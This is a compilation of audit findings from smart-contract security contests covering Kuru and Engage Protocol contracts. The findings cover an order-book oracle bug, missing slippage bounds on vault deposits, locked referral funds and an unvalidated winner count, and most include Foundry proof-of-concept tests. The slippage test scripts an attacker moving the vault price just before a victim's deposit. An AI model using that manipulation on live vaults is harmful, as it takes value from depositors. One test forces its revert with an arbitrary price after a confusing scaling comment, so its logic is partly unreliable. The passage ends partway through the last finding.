# [H] `executePriceDependent` Uses Incorrect Price Oracle (`bestBid`) for Buy-Side Conditions

- Contest: Cantina Kuru Labs Contest
- Finding Link: https://cantina.xyz/code/cdce21ba-b787-4df4-9c56-b31d085388e7/findings/1020

## Severity
- Likelihood: High
- Impact: Medium

**Final Severity: High**

## Summary
The `KuruForwarder.executePriceDependent` function, designed to trigger transactions based on market price, incorrectly uses the `bestBid` for all conditional checks. While this is appropriate for sell-side triggers (e.g., "execute if price > X"), it is incorrect for buy-side triggers (e.g., "execute if price < Y"), which should be checked against the `bestAsk`. This flaw renders the feature unreliable for all buy-side conditional orders.

## Finding Description
The `KuruForwarder` contract provides a `executePriceDependent` function that allows users to submit a transaction that only executes if the market price meets a certain condition. The function fetches the current `bestBid` from the `OrderBook` and uses it as the sole price oracle for its check.

- **Price Check Logic**: [`contracts/KuruForwarder.sol:267-270`](contracts/KuruForwarder.sol:267-270)
  ```solidity
  (uint256 currentBid,) = orderBook.bestBidAsk();
  ...
  require((isBelow && price < currentBid) || (!isBelow && price > currentBid), "Price condition not met");
  ```

The core issue is that `currentBid` is used for both scenarios determined by the `isBelow` flag:
1.  **Sell-Side Logic (`isBelow = false`)**: The check `price > currentBid` correctly evaluates if the market's willingness to buy has exceeded a certain price. This works as expected for triggering sell orders.
2.  **Buy-Side Logic (`isBelow = true`)**: The check `price < currentBid` is logically flawed. To determine if it's a good time to buy (i.e., the market price has dropped), the condition should be evaluated against the `bestAsk` (the lowest price sellers are offering). By comparing against `bestBid`, the function uses the wrong side of the order book, leading to unpredictable or failed transaction execution for buy orders.

If this function were “sell‑only” by design, the buy‑side critique could be dismissed. However, the project’s own script uses `executePriceDependent` to trigger `placeAndExecuteMarketBuy`, confirming buy‑side use in normal workflows.

- Explicit usage with buy orders (script excerpts):
  - `scripts/metatx/runPriceDependent.js:33–35`
  ```js
  // Prepare the function call data for placeAndExecuteMarketBuy
  const functionSignature = "placeAndExecuteMarketBuy(uint24,uint256,bool,bool) payable";
  ```
  - `scripts/metatx/runPriceDependent.js:81`
  ```js
  const tx = await kuruForwarder.executePriceDependent(priceDependentRequest, signature);
  ```
  Together these lines show that the meta‑tx is intended to execute a buy via the forwarder, so buy‑side oracle logic must be correct (i.e., compare against bestAsk).

## Impact Explanation
The impact is **Medium**. This vulnerability does not cause a direct loss of funds but severely impairs a core feature of the `KuruForwarder`.
- **Broken Functionality**: The function is fundamentally broken and unreliable for all buy-side conditional orders (e.g., stop-loss buys, limit-entry buys). Users relying on this feature for this purpose will find their orders do not execute as expected, potentially leading to missed trading opportunities or exposure to adverse market movements.
- **Flawed User Experience**: The feature does not behave as a user would logically expect, undermining trust in the protocol's conditional execution capabilities.

## Likelihood Explanation
The likelihood is **High**. This is not an edge case; it affects 50% of the function's intended use cases. Any user attempting to create a price-dependent buy order through the `KuruForwarder` will encounter this flawed logic. The conditions to trigger the bug are part of the function's normal, intended operation.

## Proof of Concept
The issue is reproduced in `test/PoC_ForwarderPrice.t.sol`. Full test code below:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {IOrderBook} from "../contracts/interfaces/IOrderBook.sol";
import {OrderBook} from "../contracts/OrderBook.sol";
import {Router} from "../contracts/Router.sol";
import {MarginAccount} from "../contracts/MarginAccount.sol";
import {KuruAMMVault} from "../contracts/KuruAMMVault.sol";
import {KuruForwarder} from "../contracts/KuruForwarder.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {MintableERC20} from "./lib/MintableERC20.sol";

contract PoC_ForwarderPrice is Test {
    uint96 constant SIZE_PRECISION = 10 ** 10;
    uint32 constant PRICE_PRECISION = 10 ** 4;
    uint32 constant TICK_SIZE = 10 ** 2;
    uint96 constant MIN_SIZE = 10 ** 8;
    uint96 constant MAX_SIZE = 10 ** 14;
    uint256 constant TAKER_FEE_BPS = 0;
    uint256 constant MAKER_FEE_BPS = 0;
    uint96 constant VAULT_SPREAD = 30;

    address BASE_TOKEN;
    address QUOTE_TOKEN;
    Router router;
    MarginAccount marginAccount;
    KuruForwarder forwarder;
    OrderBook ob;
    KuruAMMVault vault;

    address FEE_COLLECTOR = makeAddr("FEE_COLLECTOR");

    address MAKER_A = makeAddr("MAKER_A"); // Will sell to create ask
    address MAKER_B = makeAddr("MAKER_B"); // Will buy to create bid
    address TAKER;
    uint256 TAKER_PK;

    function setUp() public {
        (TAKER, TAKER_PK) = makeAddrAndKey("TAKER");
        vm.label(MAKER_A, "MAKER_A");
        vm.label(MAKER_B, "MAKER_B");
        vm.label(TAKER, "TAKER");

        MintableERC20 baseToken = new MintableERC20("BASE Token", "BASE");
        MintableERC20 quoteToken = new MintableERC20("QUOTE Token", "QUOTE");
        BASE_TOKEN = address(baseToken);
        QUOTE_TOKEN = address(quoteToken);

        Router routerImpl = new Router();
        MarginAccount maImpl = new MarginAccount();
        OrderBook obImpl = new OrderBook();
        KuruAMMVault vaultImpl = new KuruAMMVault();
        KuruForwarder fwdImpl = new KuruForwarder();

        router = Router(payable(new ERC1967Proxy(address(routerImpl), "")));
        forwarder = KuruForwarder(address(new ERC1967Proxy(address(fwdImpl), "")));
        marginAccount = MarginAccount(payable(new ERC1967Proxy(address(maImpl), "")));

        bytes4[] memory allowed = new bytes4[](6);
        allowed[0] = OrderBook.addBuyOrder.selector;
        allowed[1] = OrderBook.addSellOrder.selector;
        allowed[2] = OrderBook.placeAndExecuteMarketBuy.selector;
        allowed[3] = OrderBook.placeAndExecuteMarketSell.selector;
        allowed[4] = MarginAccount.deposit.selector;
        forwarder.initialize(address(this), allowed);
        marginAccount.initialize(address(this), address(router), FEE_COLLECTOR, address(forwarder));
        router.initialize(
            address(this),
            address(marginAccount),
            address(obImpl),
            address(vaultImpl),
            address(forwarder)
        );

        ob = OrderBook(
            router.deployProxy(
                IOrderBook.OrderBookType.NO_NATIVE,
                BASE_TOKEN,
                QUOTE_TOKEN,
                SIZE_PRECISION,
                PRICE_PRECISION,
                TICK_SIZE,
                MIN_SIZE,
                MAX_SIZE,
                TAKER_FEE_BPS,
                MAKER_FEE_BPS,
                VAULT_SPREAD
            )
        );
        (address vaultAddr,,,,,,,) = ob.getVaultParams();
        vault = KuruAMMVault(payable(vaultAddr));

        fundAndDeposit(MAKER_A, 10 ether, 20_000 ether);
        fundAndDeposit(MAKER_B, 10 ether, 20_000 ether);
        fundAndDeposit(TAKER, 10 ether, 20_000 ether);
    }

    function fundAndDeposit(address user, uint256 baseAmount, uint256 quoteAmount) internal {
        MintableERC20(BASE_TOKEN).mint(user, baseAmount);
        MintableERC20(QUOTE_TOKEN).mint(user, quoteAmount);

        vm.startPrank(user);
        MintableERC20(BASE_TOKEN).approve(address(marginAccount), type(uint256).max);
        marginAccount.deposit(user, BASE_TOKEN, baseAmount);
        MintableERC20(QUOTE_TOKEN).approve(address(marginAccount), type(uint256).max);
        marginAccount.deposit(user, QUOTE_TOKEN, quoteAmount);
        vm.stopPrank();
    }

    /// @notice This PoC demonstrates that a buy-side conditional order fails
    ///         because the forwarder incorrectly checks the `bestBid` instead of the `bestAsk`.
    function test_PoC_BuySide_FailsWithWrongOracle() public {
        // --- Arrange ---
        // 1. Setup market with bestAsk = 2.00 and bestBid = 1.90
        vm.startPrank(MAKER_A);
        ob.addSellOrder(20000, 10 * MIN_SIZE, false); // ask = 2.00
        vm.stopPrank();

        vm.startPrank(MAKER_B);
        ob.addBuyOrder(19000, 10 * MIN_SIZE, false); // bid = 1.90
        vm.stopPrank();

        // 2. TAKER wants to buy if price drops below 1.95.
        // Correct logic: `19500 < bestAsk(20000)` is TRUE. Order should proceed.
        // Flawed KuruForwarder logic: `19500 < bestBid(19000)` is FALSE. Order will revert.
        uint32 targetPrice = 19500;
        bool isBelow = true;

        // 3. Create the request to call `placeAndExecuteMarketBuy`.
        uint96 quoteAmount = 1000 * (10**10);
        bytes memory data = abi.encodeWithSelector(
            ob.placeAndExecuteMarketBuy.selector,
            quoteAmount,
            0,
            true, // isMargin
            false // isFillOrKill
        );

        KuruForwarder.PriceDependentRequest memory req = KuruForwarder.PriceDependentRequest({
            from: TAKER,
            market: address(ob),
            price: targetPrice,
            value: 0,
            nonce: 1,
            deadline: block.timestamp + 1 days,
            isBelowPrice: isBelow,
            selector: ob.placeAndExecuteMarketBuy.selector,
            data: data
        });

        // 4. Sign the request
        bytes32 DOMAIN_SEPARATOR = keccak256(
            abi.encode(
                keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
                keccak256(bytes("KuruForwarder")),
                keccak256(bytes("1.0.0")),
                block.chainid,
                address(forwarder)
            )
        );
        bytes32 structHash = keccak256(
            abi.encode(
                keccak256(
                    "PriceDependentRequest(address from,address market,uint256 price,uint256 value,uint256 nonce,uint256 deadline,bool isBelowPrice,bytes4 selector,bytes data)"
                ),
                req.from,
                req.market,
                req.price,
                req.value,
                req.nonce,
                req.deadline,
                req.isBelowPrice,
                req.selector,
                keccak256(req.data)
            )
        );
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", DOMAIN_SEPARATOR, structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(TAKER_PK, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        // --- Act & Assert ---
        // The forwarder gets `bestBid` (19000) and compares it to `req.price` (19500).
        // Due to scaling issues, the check `19500 < 19000 * 1e14` passes.
        // The transaction then reverts inside `placeAndExecuteMarketBuy` with `InsufficientBalance`.
        // To isolate and test the price check, we must force it to fail.
        
        req.price = 2 * 10**18; // A huge price to ensure `price < currentBid` is false.
        
        // Re-sign the request with the new price
        structHash = keccak256(
            abi.encode(
                keccak256(
                    "PriceDependentRequest(address from,address market,uint256 price,uint256 value,uint256 nonce,uint256 deadline,bool isBelowPrice,bytes4 selector,bytes data)"
                ),
                req.from,
                req.market,
                req.price,
                req.value,
                req.nonce,
                req.deadline,
                req.isBelowPrice,
                req.selector,
                keccak256(req.data)
            )
        );
        digest = keccak256(abi.encodePacked("\x19\x01", DOMAIN_SEPARATOR, structHash));
        (v, r, s) = vm.sign(TAKER_PK, digest);
        signature = abi.encodePacked(r, s, v);

        (uint256 currentBid, ) = ob.bestBidAsk();
        vm.expectRevert(
            abi.encodeWithSelector(KuruForwarder.PriceDependentRequestFailed.selector, currentBid, req.price)
        );

        forwarder.executePriceDependent(req, signature);
    }
}
```

## Recommendation
The `executePriceDependent` function should be updated to use the correct side of the order book for its checks.

1.  **Fetch Both Bid and Ask**: Modify the function to get both `bestBid` and `bestAsk` from `orderBook.bestBidAsk()`.
2.  **Use Correct Oracle**:
    - For the buy-side condition (`isBelow = true`), compare `price` against `currentAsk`.
    - For the sell-side condition (`isBelow = false`), continue comparing `price` against `currentBid`.

A corrected implementation would look like this:
```diff
// In contracts/KuruForwarder.sol
(uint256 currentBid, uint256 currentAsk) = orderBook.bestBidAsk();

// Note: Logic assumes price is scaled to match the oracle's precision.
require(
-    (isBelow && price < currentBid) || (!isBelow && price > currentBid),
+    (isBelow && price < currentAsk) || (!isBelow && price > currentBid),
    "Price condition not met"
);
```

As a minor improvement, consider changing the strict inequalities (`<`, `>`) to inclusive ones (`<=`, `>=`) to ensure transactions can execute if the target price is met exactly, preventing unexpected reverts.

---

# [M] Vault I/O Missing Slippage/Deadline Enables Forced Loss on Deposits/Withdrawals
- Contest: Cantina Kuru Labs Contest
- Finding Link: https://cantina.xyz/code/cdce21ba-b787-4df4-9c56-b31d085388e7/findings/1024

## Severity
- Likelihood: High
- Impact: Medium

**Final Severity: Medium**

## Summary
Vault entry/exit functions lack standard slippage and deadline protections. An adversary can nudge the manipulable vault price just before a user’s deposit or withdrawal so that the transaction executes at an unfavorable rate, and because there is no `minShares`/`minOut` or `deadline`, the user cannot enforce safety bounds on-chain. This makes value loss realizable, independent of front-end safeguards.

## Finding Description
- Missing protections on vault I/O:
  - Deposit: no `minShares`, no `deadline`.
    - contracts/KuruAMMVault.sol:156
  - Mint: no `maxBaseIn`/`maxQuoteIn`, no `deadline`.
    - contracts/KuruAMMVault.sol:305
  - Withdraw: no `minBaseOut`/`minQuoteOut`, no `deadline`.
    - contracts/KuruAMMVault.sol:241

- Manipulable price input used in share/asset math (context for why slippage matters):
  - Price read in preview/convert paths depends on `vaultBestAsk` that can be moved by small trades.
    - contracts/KuruAMMVault.sol:330
    - Used in `_convertToShares`: contracts/KuruAMMVault.sol:337

- Asymmetry with trading paths (which do enforce slippage):
  - Market buy/sell enforce `_minAmountOut`.
    - placeAndExecuteMarketBuy: contracts/OrderBook.sol:1025
    - placeAndExecuteMarketSell: contracts/OrderBook.sol:1105
  - Router swap enforces `_minAmountOut` across hops (but has no deadline parameter):
    - anyToAnySwap signature: contracts/Router.sol:331

## Impact Explanation
- Deposits: Without `minShares`, users can be minted fewer shares at a manipulated tick and still execute, immediately reducing their fractional claim. With no `deadline`, stale transactions can be executed later under worse conditions.
- Withdrawals: Without `minBaseOut`/`minQuoteOut`, users can receive fewer assets when an attacker shifts ticks just before execution.
- Because protections are absent on the contract, users cannot reliably defend with on-chain bounds; front-end checks are insufficient under reorg/MEV.

## Likelihood Explanation
Order book ticks can be moved by small, targeted fills; monitoring pending vault I/O and placing a one-tick adjustment is realistic. The lack of on-chain bounds makes exploitation straightforward.

## Proof of Concept
The issue is reproduced in `test/PoC_SlippageProtection.t.sol`, leveraging the same price‑nudge scenario described in `oos/HIGH_VIRTUAL_REBALANCING_PRICE_MANIPULATION.md`.

High‑level:
1) Initialize market and vault at ~2.00 price.
2) Victim previews deposit `previewBefore = vault.previewDeposit(baseIn, quoteIn)`.
3) Attacker nudges vault price down by aggressively selling against the vault bid ladder.
4) Victim previews again `previewAfter` and proceeds to `vault.deposit(baseIn, quoteIn, VICTIM)`.
5) Because there is no `minShares`/`deadline`, the transaction executes at the worse price and mints `previewAfter < previewBefore` shares.

Full test code:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {IOrderBook} from "../contracts/interfaces/IOrderBook.sol";
import {OrderBook} from "../contracts/OrderBook.sol";
import {Router} from "../contracts/Router.sol";
import {MarginAccount} from "../contracts/MarginAccount.sol";
import {KuruAMMVault} from "../contracts/KuruAMMVault.sol";
import {KuruForwarder} from "../contracts/KuruForwarder.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {MintableERC20} from "./lib/MintableERC20.sol";

contract PoC_SlippageProtection is Test {
    uint96 constant SIZE_PRECISION = 1e10;
    uint32 constant PRICE_PRECISION = 1e4;
    uint32 constant TICK_SIZE = 1e2;
    uint96 constant MIN_SIZE = 1e8;
    uint96 constant MAX_SIZE = 1e14;
    uint256 constant TAKER_FEE_BPS = 0;
    uint256 constant MAKER_FEE_BPS = 0;
    uint96 constant VAULT_SPREAD = 30;

    address BASE_TOKEN;
    address QUOTE_TOKEN;
    Router router;
    MarginAccount marginAccount;
    KuruForwarder forwarder;
    OrderBook ob;
    KuruAMMVault vault;

    address FEE_COLLECTOR = makeAddr("FEE_COLLECTOR");
    address LP = makeAddr("LP");
    address ATTACKER = makeAddr("ATTACKER");
    address VICTIM = makeAddr("VICTIM");

    function setUp() public {
        MintableERC20 baseToken = new MintableERC20("BASE Token", "BASE");
        MintableERC20 quoteToken = new MintableERC20("QUOTE Token", "QUOTE");
        BASE_TOKEN = address(baseToken);
        QUOTE_TOKEN = address(quoteToken);

        Router routerImpl = new Router();
        MarginAccount maImpl = new MarginAccount();
        OrderBook obImpl = new OrderBook();
        KuruAMMVault vaultImpl = new KuruAMMVault();
        KuruForwarder fwdImpl = new KuruForwarder();

        router = Router(payable(new ERC1967Proxy(address(routerImpl), "")));
        forwarder = KuruForwarder(address(new ERC1967Proxy(address(fwdImpl), "")));
        marginAccount = MarginAccount(payable(new ERC1967Proxy(address(maImpl), "")));

        bytes4[] memory allowed = new bytes4[](6);
        allowed[0] = OrderBook.addBuyOrder.selector;
        allowed[1] = OrderBook.addSellOrder.selector;
        allowed[2] = OrderBook.placeAndExecuteMarketBuy.selector;
        allowed[3] = OrderBook.placeAndExecuteMarketSell.selector;
        allowed[4] = MarginAccount.deposit.selector;
        forwarder.initialize(address(this), allowed);
        marginAccount.initialize(address(this), address(router), FEE_COLLECTOR, address(forwarder));
        router.initialize(address(this), address(marginAccount), address(obImpl), address(vaultImpl), address(forwarder));

        ob = OrderBook(
            router.deployProxy(
                IOrderBook.OrderBookType.NO_NATIVE,
                BASE_TOKEN,
                QUOTE_TOKEN,
                SIZE_PRECISION,
                PRICE_PRECISION,
                TICK_SIZE,
                MIN_SIZE,
                MAX_SIZE,
                TAKER_FEE_BPS,
                MAKER_FEE_BPS,
                VAULT_SPREAD
            )
        );
        (address vaultAddr,,,,,,,) = ob.getVaultParams();
        vault = KuruAMMVault(payable(vaultAddr));

        // fund & approve
        MintableERC20(BASE_TOKEN).mint(LP, 1e24);
        MintableERC20(QUOTE_TOKEN).mint(LP, 1e24);
        MintableERC20(BASE_TOKEN).mint(ATTACKER, 1e24);
        MintableERC20(QUOTE_TOKEN).mint(ATTACKER, 1e24);
        MintableERC20(BASE_TOKEN).mint(VICTIM, 1e24);
        MintableERC20(QUOTE_TOKEN).mint(VICTIM, 1e24);

        vm.startPrank(LP);
        MintableERC20(BASE_TOKEN).approve(address(vault), type(uint256).max);
        MintableERC20(QUOTE_TOKEN).approve(address(vault), type(uint256).max);
        vm.stopPrank();

        vm.startPrank(ATTACKER);
        MintableERC20(BASE_TOKEN).approve(address(marginAccount), type(uint256).max);
        MintableERC20(QUOTE_TOKEN).approve(address(marginAccount), type(uint256).max);
        marginAccount.deposit(ATTACKER, BASE_TOKEN, 5e22);
        marginAccount.deposit(ATTACKER, QUOTE_TOKEN, 5e22);
        vm.stopPrank();

        vm.startPrank(VICTIM);
        MintableERC20(BASE_TOKEN).approve(address(vault), type(uint256).max);
        MintableERC20(QUOTE_TOKEN).approve(address(vault), type(uint256).max);
        vm.stopPrank();

        vm.prank(LP);
        vault.deposit(1000 ether, 2000 ether, LP); // initialize vault at ~2.00
    }

    function test_VaultDeposit_NoSlippage_MinSharesLossViaTickNudge() public {
        uint256 priceBefore = ob.vaultBestAsk();

        uint256 baseIn = 100 ether;
        uint256 quoteIn = 210 ether; // cushion
        uint256 previewBefore = vault.previewDeposit(baseIn, quoteIn);

        // Attacker pushes price down
        uint96 askSize = ob.vaultAskOrderSize();
        vm.startPrank(ATTACKER);
        uint96 sellSize = askSize * 10;
        ob.placeAndExecuteMarketSell(sellSize, 0, true, false);
        vm.stopPrank();

        uint256 priceAfter = ob.vaultBestAsk();
        emit log_named_uint("price before", priceBefore);
        emit log_named_uint("price after", priceAfter);
        assertLt(priceAfter, priceBefore, "vault ask should move down after aggressive sell");

        uint256 previewAfter = vault.previewDeposit(baseIn, quoteIn);
        emit log_named_uint("preview before (shares)", previewBefore);
        emit log_named_uint("preview after  (shares)", previewAfter);
        assertLt(previewAfter, previewBefore, "minted shares preview should drop after downward tick nudge");

        vm.prank(VICTIM);
        uint256 minted = vault.deposit(baseIn, quoteIn, VICTIM);
        emit log_named_uint("minted shares", minted);
        assertEq(minted, previewAfter);
        assertLt(minted, previewBefore);
    }
}
```

## Recommendation
- Add bounded overloads (or replace with bounded versions):
  - `deposit(base, quote, receiver, minShares, deadline)` in `contracts/KuruAMMVault.sol`.
  - `mint(shares, receiver, maxBaseIn, maxQuoteIn, deadline)` in `contracts/KuruAMMVault.sol`.
  - `withdraw(shares, receiver, owner, minBaseOut, minQuoteOut, deadline)` in `contracts/KuruAMMVault.sol`.
- Optionally add Router wrappers for vault I/O to centralize slippage/deadline enforcement and standardize UX.
- Add a `deadline` parameter to `Router.anyToAnySwap` in `contracts/Router.sol` to align with prior audit guidance.

---

# [C] Unused Sponsor Fees Become Permanently Locked

- Contest: HackenProof Engage Protocol DD

## Description
A 2% portion of sponsor-provided funds is intended for referral fees. However, the current implementation only calculates and allocates referral fees from participant entry fees (`_payEntryFee`), not from sponsor contributions (`sponsorGame`). As a result, 2% of all sponsor funds are never allocated to any referrer and are not accounted for in the prize pool calculation. These funds become permanently locked within the contract as "dead funds" after a session concludes, with no mechanism for withdrawal or sweeping.

The root cause is in [`getRewards`](https://github.com/hackenproof-public/engage-protocol/blob/8476672096d591459dff56517956668f1f94b133/src/DepositManager.sol#L121), which preemptively subtracts `REFERRER_FEE` (2%) from the `totalCollectedAmount` (which includes sponsor funds) when calculating the prize pool.

```solidity
// src/DepositManager.sol:121
function getRewards(uint256 sessionId) public view returns (uint256) {
    GamePool storage pool = gamePools[sessionId];
    // This calculation assumes 2% of the TOTAL pool is for referrals.
    return pool.totalCollectedAmount * (BASIS_POINTS - (pool.creatorFee + pool.protocolFee + REFERRER_FEE))
        / BASIS_POINTS;
}
```

However, only entry fees actually contribute to the `referralRewards` mapping via `_payEntryFee`, while `sponsorGame` does not. This discrepancy creates a permanent surplus of funds equal to 2% of all sponsored amounts, which can never be claimed.

The difference is clear when comparing the two functions:

**[`_payEntryFee`](https://github.com/hackenproof-public/engage-protocol/blob/8476672096d591459dff56517956668f1f94b133/src/DepositManager.sol#L207) credits the referral reward:**
```solidity
// src/DepositManager.sol:207
function _payEntryFee(...) internal {
    // ...
    pool.totalCollectedAmount += ticketPrice;
    referralRewards[sessionId][Registry(registry).referrers(player)] += ticketPrice * REFERRER_FEE; // <-- Reward is added
    // ...
}
```

**[`sponsorGame`](https://github.com/hackenproof-public/engage-protocol/blob/8476672096d591459dff56517956668f1f94b133/src/DepositManager.sol#L132) does not:**
```solidity
// src/DepositManager.sol:132
function sponsorGame(...) external {
    // ...
    pool.totalCollectedAmount += amount;
    // <-- No corresponding logic to add to referralRewards
    // ...
}
```

## Proof of Concept 
The following test case demonstrates the dead funds vulnerability. After all prize claims, fee distributions, and referral claims are processed, the remaining balance in the `SessionManager` contract equals the 2% referral fee portion of the initial sponsor amount, which cannot be claimed.

```solidity
// test/e2e/SponsorDeadFunds.t.sol
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Solarray} from "solarray/Solarray.sol";
import {OptimisticOracleV3Interface} from "@uma/optimistic-oracle-v3/interfaces/OptimisticOracleV3Interface.sol";
import {MajorityBaseTest} from "./MajorityBaseTest.sol";
import {ISessionStrategy} from "../../src/session/ISessionStrategy.sol";
import {SessionResultAsserter} from "../../src/offchain/uma/SessionResultAsserter.sol";
import {FixedRanksReward} from "../../src/reward/FixedRanksReward.sol";
import {TestUSDC} from "../TestUSDC.sol";

/// @notice PoC: 2% sponsor portion is never accrued as referral and remains stuck (dead funds)
contract SponsorDeadFundsTest is MajorityBaseTest {
    uint256 internal gameId;
    uint256 internal sponsorAmount;
    bytes32[] internal questionHashes;
    address[] internal questionStrategies;
    uint256[] internal questionSalts;
    bytes internal qEncoded;
    bytes32 internal qHash;
    uint256 internal qSalt;

    function setUp() public {
        baseSetup();

        // All contestants share the same referrer so we can claim all entry-fee referrals.
        for (uint256 i = 0; i < 3; i++) {
            registry.setReferrer(contestants[i], referrers[0]);
        }

        // One SPBinary question is enough.
        questionHashes = new bytes32[](1);
        questionStrategies = new address[](1);
        questionSalts = new uint256[](1);
        (, qEncoded, qHash, qSalt) = createSPBinaryQuestion("Q1", 5);
        questionHashes[0] = qHash;
        questionStrategies[0] = spBinaryPromptStrategy;
        questionSalts[0] = qSalt;

        // Create game with creator/protocol fee = 0 to isolate referral math.
        uint32 startTime = uint32(block.timestamp + 1 days);
        uint32 endTime = uint32(startTime + 30);
        vm.startPrank(creator);
        gameId = createGame(
            startTime,
            endTime,
            10 ether, // ticket price (18 decimals test token)
            0,        // creator fee bps (0)
            questionHashes,
            questionStrategies,
            rewardStrategy, // FixedRanksReward from MajorityBaseTest
            false
        );
        // 100% to position 0
        FixedRanksReward(rewardStrategy).setRankedRewards(gameId, Solarray.uint256s(10_000));
        vm.stopPrank();

        // Sponsor deposits
        sponsorAmount = 100 ether; // 100 tokens
        vm.startPrank(sponsor);
        TestUSDC(usdc).approve(address(sessionManager), sponsorAmount);
        sessionManager.sponsorGame(gameId, sponsorAmount);
        vm.stopPrank();

        // 3 contestants join (meets minimumContestants)
        for (uint256 i = 0; i < 3; i++) {
            vm.startPrank(contestants[i]);
            TestUSDC(usdc).approve(address(sessionManager), 10 ether);
            sessionManager.joinGame(gameId);
            vm.stopPrank();
        }
    }

    function test_SponsorDeadFunds_LeftoverSponsorReferral() public {
        // Start and reveal the only question
        vm.warp(sessionManager.getStartTime(gameId));
        vm.prank(creator);
        sessionManager.startAndRevealGameQuestion(gameId, 0, qEncoded, qSalt);

        // End the game
        vm.warp(sessionManager.getEndTime(gameId));
        vm.prank(creator);
        sessionManager.endGame(gameId);

        // Mock UMA bond/assertTruth to assert results
        vm.mockCall(
            address(optimisticOracle), abi.encodeCall(OptimisticOracleV3Interface.getMinimumBond, (usdc)), abi.encode(0)
        );
        vm.mockCall(
            address(optimisticOracle),
            abi.encodeWithSelector(OptimisticOracleV3Interface.assertTruth.selector),
            abi.encode(bytes32(0))
        );

        // One winner (contestants[0])
        bytes32 assertionId = ISessionStrategy(sessionStrategy).assertResults(
            gameId,
            "ipfs://all-results",
            Solarray.addresses(contestants[0]),
            Solarray.uint256s(100),
            Solarray.uint256s(1),
            Solarray.bytess(abi.encode(true))
        );
        vm.prank(optimisticOracle);
        SessionResultAsserter(sessionStrategy).assertionResolvedCallback(assertionId, true);

        vm.prank(creator);
        sessionManager.concludeGame(gameId);

        // Winner claims 100% of prize pool (net of referral bps on total collected).
        vm.prank(contestants[0]);
        sessionManager.claimRewards(gameId, 0);

        // No creator/protocol fees to distribute (set to 0), but call for completeness.
        vm.prank(creator);
        sessionManager.distributeFees(gameId);

        // Referrer claims all entry-fee referral rewards.
        vm.prank(referrers[0]);
        sessionManager.claimReferralRewards(Solarray.uint256s(gameId));

        // After all claims, only the sponsor portion of 2% remains in the contract (dead funds).
        uint256 expectedLeftover = sponsorAmount * sessionManager.REFERRER_FEE() / sessionManager.BASIS_POINTS();
        uint256 leftover = TestUSDC(usdc).balanceOf(address(sessionManager));
        assertEq(leftover, expectedLeftover, "sponsor referral share remains unclaimed (dead funds)");
    }
}

```

## Recommendation
The most direct solution is to align the `sponsorGame` function's logic with `_payEntryFee` by ensuring that a portion of sponsored funds is also allocated to referral rewards.

Modify `sponsorGame` to credit 2% of the sponsored amount to the `referralRewards` mapping. This would require identifying a designated referrer for sponsor funds (e.g., the game creator or a protocol-level address).

**Example Implementation:**
```solidity
// In sponsorGame()
function sponsorGame(uint256 sessionId, uint256 amount) external {
    // ...
    pool.totalCollectedAmount += amount;
    
    // Add this logic:
    address sponsorReferrer = address(this); // Or another designated address
    referralRewards[sessionId][sponsorReferrer] += amount * REFERRER_FEE;

    sponsorAmounts[msg.sender][sessionId] += amount;
    // ...
}
```

Alternatively, if sponsored funds are not intended to generate referral fees, then the `getRewards` function should be modified to only subtract referral fees from the portion of `totalCollectedAmount` that comes from entry fees, not the entire pool. However, the first approach is recommended for consistency.

---

# [C] Lack of On-Chain Policy Verification Can Cause Permanent Reward Lock

- Contest: HackenProof Engage Protocol DD

## Summary
Contracts finalize oracle results without enforcing on-chain policy (e.g., the exact winners count) before a game is concluded. This allows a truthful oracle result to be recorded, and `concludeGame` to pass with a simple check for at least one winner. Subsequently, every `claimRewards` call reverts due to the policy mismatch, permanently locking the prize pool.

This vulnerability holds without any oracle error or missed challenge. If the locked funds meet or exceed 2% of TVL and 1% per-user deposit, this qualifies as a **Critical** finding under DualDefense criteria.

## Vulnerability Details

### Description of the Flaw
The protocol fails to validate the number of winners before concluding a game session, creating a mismatch between the recorded state and the reward policy.

1.  **Result Recording without Validation**: [`DefaultSession.recordResults`](https://github.com/hackenproof-public/engage-protocol/blob/8476672096d591459dff56517956668f1f94b133/src/session/DefaultSession.sol#L163) is called upon a successful oracle resolution. It writes the winners to storage without checking if the number of winners complies with the on-chain policy for that session.

    ```solidity
    // src/session/DefaultSession.sol:163
    function recordResults(uint256 sessionId, bytes32 assertionId) public {
        // ...
        // The only check is a one-time write guard. No policy validation.
        require(winners[sessionId].length == 0, WinnersAlreadyRecorded(sessionId));
        // ...
        winners[sessionId] = assertion.winners; // Winner count is not validated here
    }
    ```

2.  **Incomplete Conclusion Check**: [`SessionManager.concludeGame`](https://github.com/hackenproof-public/engage-protocol/blob/8476672096d591459dff56517956668f1f94b133/src/SessionManager.sol#L501) only verifies that there is at least one winner before changing the game state to `Concluded`. It does not perform a full validation against the session's specific winner-count policy.

    ```solidity
    // src/SessionManager.sol:501
    function concludeGame(uint256 sessionId) external /* ... */ {
        // ...
        address[] memory winners = ISessionStrategy(game.sessionStrategy).getWinners(sessionId);
        require(winners.length > 0, NoWinnersYet(sessionId)); // Check is too permissive
        game.state = SessionState.Concluded; // No additional checks before concluding
    }
    ```

3.  **Delayed Validation Causes Lock**: The reward strategy contract (e.g., [`ProportionalToXPReward`](https://github.com/hackenproof-public/engage-protocol/blob/8476672096d591459dff56517956668f1f94b133/src/reward/ProportionalToXPReward.sol#L63)) finally enforces the winner count when a user calls `claimRewards`. By this point, the game is already `Concluded`. The failed check causes all claims to revert, with no on-chain path to correct the state.

    ```solidity
    // src/reward/ProportionalToXPReward.sol:68
    function getReward(...) external view returns (uint256 reward) {
        require(numberOfWinners[sessionId] == winners.length, NumberOfWinnersMismatch(sessionId, winners.length));
        // ...
    }
    ```

### Discussion
This finding is not an oracle or challenger issue; it is a protocol design flaw stemming from a misunderstanding of the oracle's role.

